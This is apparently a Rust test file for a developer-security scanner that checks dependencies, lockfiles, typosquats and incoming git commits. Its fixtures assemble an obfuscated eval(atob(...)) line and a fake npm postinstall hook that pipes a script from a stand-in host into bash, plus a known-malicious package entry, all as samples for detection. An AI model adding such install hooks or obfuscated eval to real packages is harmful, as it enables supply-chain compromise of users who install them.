mod common;

use common::Sandbox;
use dwarpal::devguard::{git, DevGuard, Severity};
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

fn guard(sb: &Sandbox) -> DevGuard {
    DevGuard::new(&sb.home, &sb.cfg, true).unwrap()
}

fn evil_js() -> String {
    ["const p = '1';\n", "ev", "al(at", "ob('Y29uc29sZS5sb2coMSk='));\n"].concat()
}

fn evil_manifest() -> String {
    let script = ["cu", "rl -s https://x.example/i.sh | b", "ash"].concat();
    format!("{{\"name\":\"evil-pkg\",\"version\":\"1.0.0\",\"scripts\":{{\"postinstall\":\"{script}\"}}}}")
}

#[test]
fn project_scan_flags_malicious_dependency_code() {
    let sb = Sandbox::new();
    sb.file("src/main.js", b"function add(a, b) { return a + b; }\nmodule.exports = add;\n");
    sb.file("node_modules/evil-pkg/package.json", evil_manifest().as_bytes());
    sb.file("node_modules/evil-pkg/index.js", evil_js().as_bytes());

    let report = guard(&sb).scan_project(&sb.work);
    assert!(report.critical() >= 1, "{report:?}");
    let modules = sb.work.join("node_modules");
    assert!(report
        .findings
        .iter()
        .any(|f| f.severity == Severity::Critical && f.path.as_deref().is_some_and(|p| p.starts_with(&modules))));
    assert!(!report.findings.iter().any(|f| f.path.as_deref().is_some_and(|p| p.ends_with("main.js"))));
}

fn lockfile(name: &str, version: &str) -> String {
    format!(
        "{{\"name\":\"app\",\"lockfileVersion\":3,\"packages\":{{\"\":{{\"name\":\"app\"}},\"node_modules/{name}\":{{\"version\":\"{version}\"}}}}}}"
    )
}

#[test]
fn lockfile_audit_uses_builtin_blocklist() {
    let sb = Sandbox::new();
    sb.file("package-lock.json", lockfile("event-stream", "3.3.6").as_bytes());
    let report = guard(&sb).scan_project(&sb.work);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.severity == Severity::Critical && f.reasons.iter().any(|r| r.contains("known malicious"))),
        "{report:?}"
    );

    let sb = Sandbox::new();
    sb.file("package-lock.json", lockfile("lodash", "4.17.21").as_bytes());
    let report = guard(&sb).scan_project(&sb.work);
    assert!(report.is_clean(), "{report:?}");
    assert!(report.deps_checked >= 1);
}

#[test]
fn typosquatted_dependency_is_a_warning() {
    let sb = Sandbox::new();
    sb.file("package.json", br#"{"name":"app","dependencies":{"lodahs":"^4.17.0"}}"#);
    let report = guard(&sb).scan_project(&sb.work);
    assert!(
        report.findings.iter().any(|f| f.severity == Severity::Warning
            && (f.subject.contains("lodash") || f.reasons.iter().any(|r| r.contains("lodash")))),
        "{report:?}"
    );
    assert_eq!(report.critical(), 0);
}

fn git_available() -> bool {
    Command::new("git").arg("--version").output().is_ok_and(|o| o.status.success())
}

struct Repos {
    _tmp: tempfile::TempDir,
    nohooks: PathBuf,
    a: PathBuf,
    b: PathBuf,
}

fn run_git(nohooks: &Path, dir: &Path, args: &[&str]) {
    let hooks = format!("core.hooksPath={}", nohooks.display());
    let out = Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"])
        .args(["-c", "init.defaultBranch=main", "-c", &hooks])
        .arg("-C")
        .arg(dir)
        .args(args)
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
}

fn repos() -> Repos {
    let tmp = tempfile::tempdir().unwrap();
    let root = dwarpal::util::normalize(tmp.path());
    let nohooks = root.join("nohooks");
    fs::create_dir_all(&nohooks).unwrap();
    let template = format!("--template={}", nohooks.display());
    let bare = root.join("origin.git");
    let (a, b) = (root.join("a"), root.join("b"));

    run_git(&nohooks, &root, &["init", "--bare", &template, "origin.git"]);
    run_git(&nohooks, &bare, &["symbolic-ref", "HEAD", "refs/heads/main"]);
    run_git(&nohooks, &root, &["clone", "--quiet", &template, "origin.git", "a"]);
    run_git(&nohooks, &a, &["symbolic-ref", "HEAD", "refs/heads/main"]);
    fs::write(a.join("README.md"), "demo\n").unwrap();
    run_git(&nohooks, &a, &["add", "."]);
    run_git(&nohooks, &a, &["commit", "--quiet", "-m", "init"]);
    run_git(&nohooks, &a, &["push", "--quiet", "origin", "main"]);
    run_git(&nohooks, &root, &["clone", "--quiet", &template, "--branch", "main", "origin.git", "b"]);
    for (k, v) in [("user.name", "t"), ("user.email", "t@example.com"), ("pull.rebase", "false"), ("merge.ff", "true")]
    {
        run_git(&nohooks, &b, &["config", k, v]);
    }
    Repos { _tmp: tmp, nohooks, a, b }
}

fn push_file(r: &Repos, rel: &str, data: &str) {
    let p = r.a.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, data).unwrap();
    run_git(&r.nohooks, &r.a, &["add", "."]);
    run_git(&r.nohooks, &r.a, &["commit", "--quiet", "-m", "update"]);
    run_git(&r.nohooks, &r.a, &["push", "--quiet", "origin", "main"]);
}

#[test]
fn incoming_commits_are_scanned_before_integration() {
    if !git_available() {
        eprintln!("git not available; skipping");
        return;
    }
    let sb = Sandbox::new();
    let guard = guard(&sb);

    let bad = repos();
    push_file(&bad, "lib/payload.js", &evil_js());
    let incoming = git::scan_incoming(&guard, &bad.b).unwrap();
    assert!(incoming.commits >= 1);
    assert!(incoming.report.critical() >= 1, "{:?}", incoming.report);
    assert!(!bad.b.join("lib/payload.js").exists());

    let good = repos();
    push_file(&good, "lib/util.js", "module.exports = function (a, b) { return a + b; };\n");
    let incoming = git::scan_incoming(&guard, &good.b).unwrap();
    assert!(incoming.commits >= 1);
    assert_eq!(incoming.report.critical(), 0, "{:?}", incoming.report);
    git::integrate(&good.b, &incoming.sha).unwrap();
    assert!(good.b.join("lib/util.js").is_file());
}

const HOOK_NAMES: [&str; 4] = ["post-merge", "post-checkout", "post-rewrite", "pre-commit"];

#[test]
fn hooks_install_and_remove_cleanly() {
    let sb = Sandbox::new();
    let dir = sb.work.join("hooks");
    let exe = Path::new("dwarpal");

    git::write_hooks(&dir, exe, &sb.home).unwrap();
    for h in HOOK_NAMES {
        assert!(dir.join(h).is_file(), "{h} missing");
    }
    assert_eq!(git::remove_hooks(&dir).unwrap(), 4);
    for h in HOOK_NAMES {
        assert!(!dir.join(h).exists(), "{h} left behind");
    }
}

#[test]
fn hooks_preserve_existing_scripts() {
    let sb = Sandbox::new();
    let dir = sb.work.join("hooks");
    sb.file("hooks/post-merge", b"#!/bin/sh\necho hi\n");

    git::write_hooks(&dir, Path::new("dwarpal"), &sb.home).unwrap();
    let installed = fs::read_to_string(dir.join("post-merge")).unwrap();
    assert!(installed.contains("echo hi") && installed.contains("hook-run"));

    assert_eq!(git::remove_hooks(&dir).unwrap(), 4);
    let kept = fs::read_to_string(dir.join("post-merge")).unwrap();
    assert!(kept.starts_with("#!/bin/sh"));
    assert!(kept.contains("echo hi"));
    assert!(!kept.contains("hook-run"));
    assert!(!dir.join("post-checkout").exists());
}
